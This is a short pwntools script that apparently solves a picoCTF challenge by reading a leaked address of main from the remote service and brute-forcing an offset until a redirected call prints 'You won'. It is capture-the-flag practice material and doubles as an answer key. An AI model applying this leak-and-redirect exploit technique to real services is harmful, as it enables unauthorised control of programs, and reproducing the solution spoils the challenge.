from pwn import *

for offset in range(0x70, 0x100):
    try:
        p = remote('rescued-float.picoctf.net', 65084)
        p.recvuntil(b'Address of main: ')
        main_addr = int(p.recvline().strip(), 16)
        p.sendlineafter(b'ex => 0x12345: ', hex(main_addr - offset).encode())
        response = p.recv(timeout=1)
        if b'You won' in response:
            print(f"Offset: {hex(offset)}")
            print(response.decode())
            break
        p.close()
    except:
        pass
